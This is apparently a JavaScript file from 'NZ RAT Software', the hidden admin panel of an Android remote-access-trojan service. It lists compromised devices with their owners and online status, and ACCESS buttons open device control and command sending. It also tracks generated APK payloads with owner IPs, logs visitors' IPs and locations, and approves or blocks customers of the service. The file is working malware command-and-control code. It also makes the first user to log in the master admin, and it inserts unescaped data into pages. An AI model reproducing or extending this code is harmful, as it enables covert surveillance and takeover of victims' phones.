// NZ RAT Software - Hidden Admin Panel
// Developer: Nawab Zada Hacker ☠️🦅
// Path is intentionally obfuscated

let isAdmin = false;

async function adminLogin() {
  const email = document.getElementById('adminEmail').value.trim();
  const pass = document.getElementById('adminPass').value;
  const msg = document.getElementById('adminLoginMsg');

  if (!email || !pass) {
    msg.textContent = 'Email and password required';
    msg.className = 'msg error';
    return;
  }

  msg.textContent = 'Authenticating...';
  msg.className = 'msg info';

  try {
    const cred = await auth.signInWithEmailAndPassword(email, pass);
    const uid = cred.user.uid;

    // Check if this user is in admins node
    const adminSnap = await db.ref('admins/' + uid).once('value');
    if (!adminSnap.exists()) {
      // First time setup: if no admins exist at all, make this user admin
      const allAdmins = await db.ref('admins').once('value');
      if (!allAdmins.exists() || Object.keys(allAdmins.val() || {}).length === 0) {
        await db.ref('admins/' + uid).set({
          email: email,
          role: 'master',
          createdAt: Date.now()
        });
        // Also approve the user account
        await db.ref('users/' + uid).update({ status: 'approved', username: 'Admin', role: 'admin' });
      } else {
        await auth.signOut();
        msg.textContent = 'Not authorized as admin';
        msg.className = 'msg error';
        return;
      }
    }

    isAdmin = true;
    document.getElementById('adminLogin').style.display = 'none';
    document.getElementById('adminDash').style.display = 'flex';
    loadAllAdminData();
  } catch (err) {
    msg.textContent = 'Login failed: ' + (err.message || 'Invalid credentials');
    msg.className = 'msg error';
  }
}

function adminLogout() {
  auth.signOut().then(() => {
    isAdmin = false;
    document.getElementById('adminDash').style.display = 'none';
    document.getElementById('adminLogin').style.display = 'flex';
  });
}

function adminPage(page) {
  document.querySelectorAll('[id^="apage-"]').forEach(p => p.style.display = 'none');
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.getElementById('apage-' + page).style.display = 'block';
  document.querySelector('[data-page="' + page + '"]').classList.add('active');
}

function loadAllAdminData() {
  loadAllDevices();
  loadVisitors();
  loadRequests();
  loadApkUsers();
  loadStats();
}

function loadStats() {
  db.ref('devices').on('value', s => {
    document.getElementById('aStatDevices').textContent = Object.keys(s.val() || {}).length;
  });
  db.ref('users').on('value', s => {
    const users = s.val() || {};
    let approved = 0, pending = 0;
    Object.values(users).forEach(u => {
      if (u.status === 'approved') approved++;
      if (u.status === 'pending') pending++;
    });
    document.getElementById('aStatUsers').textContent = approved;
    document.getElementById('aStatPending').textContent = pending;
  });
  db.ref('visitors').on('value', s => {
    document.getElementById('aStatVisitors').textContent = Object.keys(s.val() || {}).length;
  });
}

function loadAllDevices() {
  db.ref('devices').on('value', async (snap) => {
    const devices = snap.val() || {};
    const tbody = document.getElementById('allDevicesBody');
    const ids = Object.keys(devices);

    if (ids.length === 0) {
      tbody.innerHTML = '<tr><td colspan="6" style="text-align:center;color:#666;">No devices yet</td></tr>';
      return;
    }

    // Get owner names
    const usersSnap = await db.ref('users').once('value');
    const users = usersSnap.val() || {};
    const now = Date.now();

    let html = '';
    ids.forEach(id => {
      const d = devices[id];
      const owner = users[d.ownerUid] || {};
      const isOnline = d.lastSeen && (now - d.lastSeen) < 120000;
      html += `<tr>
        <td>${d.model || id.substring(0,12)}</td>
        <td>${owner.username || d.ownerUid?.substring(0,8) || 'Unknown'}</td>
        <td>${d.androidVersion || '?'}</td>
        <td>${d.lastSeen ? new Date(d.lastSeen).toLocaleString() : 'Never'}</td>
        <td><span class="badge ${isOnline ? 'badge-online' : 'badge-offline'}">${isOnline ? 'Online' : 'Offline'}</span></td>
        <td class="action-btns">
          <button class="btn-access" onclick="adminAccessDevice('${id}')">ACCESS</button>
          <button class="btn-block" onclick="adminDisconnectDevice('${id}')">DISCONNECT</button>
        </td>
      </tr>`;
    });
    tbody.innerHTML = html;
  });
}

function loadVisitors() {
  db.ref('visitors').orderByChild('timestamp').limitToLast(100).on('value', (snap) => {
    const visitors = snap.val() || {};
    const tbody = document.getElementById('visitorsBody');
    const ids = Object.keys(visitors).sort((a, b) => (visitors[b].timestamp || 0) - (visitors[a].timestamp || 0));

    if (ids.length === 0) {
      tbody.innerHTML = '<tr><td colspan="4" style="text-align:center;color:#666;">No visitors yet</td></tr>';
      return;
    }

    let html = '';
    ids.forEach(id => {
      const v = visitors[id];
      html += `<tr>
        <td>${v.ip || 'Unknown'}</td>
        <td>${v.city || '?'}, ${v.country || '?'}</td>
        <td>${v.date ? new Date(v.date).toLocaleString() : new Date(v.timestamp).toLocaleString()}</td>
        <td style="max-width:200px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="${v.userAgent || ''}">${(v.userAgent || '').substring(0, 50)}...</td>
      </tr>`;
    });
    tbody.innerHTML = html;
  });
}

function loadRequests() {
  db.ref('pendingUsers').on('value', (snap) => {
    const pending = snap.val() || {};
    // Also check users with pending status
    db.ref('users').once('value', (uSnap) => {
      const users = uSnap.val() || {};
      const tbody = document.getElementById('requestsBody');
      let rows = [];

      // From pendingUsers
      Object.keys(pending).forEach(uid => {
        const p = pending[uid];
        rows.push({ uid, ...p });
      });

      // From users with pending/blocked/rejected
      Object.keys(users).forEach(uid => {
        const u = users[uid];
        if (u.status === 'pending' || u.status === 'blocked' || u.status === 'rejected') {
          if (!rows.find(r => r.uid === uid)) {
            rows.push({ uid, ...u });
          }
        }
      });

      rows.sort((a, b) => (b.createdAt || 0) - (a.createdAt || 0));

      if (rows.length === 0) {
        tbody.innerHTML = '<tr><td colspan="6" style="text-align:center;color:#666;">No pending requests</td></tr>';
        return;
      }

      let html = '';
      rows.forEach(r => {
        const statusClass = r.status === 'pending' ? 'badge-pending' : r.status === 'blocked' ? 'badge-blocked' : r.status === 'rejected' ? 'badge-blocked' : 'badge-approved';
        html += `<tr>
          <td>${r.username || 'N/A'}</td>
          <td>${r.email || 'N/A'}</td>
          <td>${r.ip || 'N/A'}</td>
          <td>${r.createdAt ? new Date(r.createdAt).toLocaleString() : 'N/A'}</td>
          <td><span class="badge ${statusClass}">${r.status || 'pending'}</span></td>
          <td class="action-btns">
            <button class="btn-accept" onclick="acceptUser('${r.uid}')">ACCEPT</button>
            <button class="btn-reject" onclick="rejectUser('${r.uid}')">REJECT</button>
            <button class="btn-block" onclick="blockUser('${r.uid}')">BLOCK</button>
          </td>
        </tr>`;
      });
      tbody.innerHTML = html;
    });
  });
}

function loadApkUsers() {
  db.ref('apkBuilds').on('value', (snap) => {
    const builds = snap.val() || {};
    const tbody = document.getElementById('apkUsersBody');
    const ids = Object.keys(builds).sort((a, b) => (builds[b].createdAt || 0) - (builds[a].createdAt || 0));

    if (ids.length === 0) {
      tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#666;">No APK builds yet</td></tr>';
      return;
    }

    let html = '';
    ids.forEach(id => {
      const b = builds[id];
      html += `<tr>
        <td>${b.ownerUsername || b.ownerUid?.substring(0, 8) || 'Unknown'}</td>
        <td>${b.appName || 'N/A'}</td>
        <td>${b.packageName || 'N/A'}</td>
        <td>${b.ownerIp || 'N/A'}</td>
        <td>${b.createdAt ? new Date(b.createdAt).toLocaleString() : 'N/A'}</td>
      </tr>`;
    });
    tbody.innerHTML = html;
  });
}

async function acceptUser(uid) {
  await db.ref('users/' + uid).update({ status: 'approved', approvedAt: Date.now() });
  await db.ref('pendingUsers/' + uid).remove();
  alert('User approved!');
}

async function rejectUser(uid) {
  await db.ref('users/' + uid).update({ status: 'rejected' });
  await db.ref('pendingUsers/' + uid).remove();
  alert('User rejected.');
}

async function blockUser(uid) {
  await db.ref('users/' + uid).update({ status: 'blocked' });
  await db.ref('pendingUsers/' + uid).remove();
  alert('User blocked.');
}

function adminAccessDevice(deviceId) {
  // Admin can open control for any device
  // Redirect to a control view or open in new context
  window.open('../public/dashboard.html?adminDevice=' + deviceId, '_blank');
  alert('Device access: ' + deviceId + '\nOpen user dashboard or use Firebase console to send commands to devices/' + deviceId + '/commands');
}

function adminDisconnectDevice(deviceId) {
  if (!confirm('Force disconnect this device from all users?')) return;
  db.ref('devices/' + deviceId).remove();
  db.ref('globalDevices/' + deviceId).remove();
}

// Auto check
auth.onAuthStateChanged(async (user) => {
  if (user) {
    const adminSnap = await db.ref('admins/' + user.uid).once('value');
    if (adminSnap.exists()) {
      isAdmin = true;
      document.getElementById('adminLogin').style.display = 'none';
      document.getElementById('adminDash').style.display = 'flex';
      loadAllAdminData();
    }
  }
});
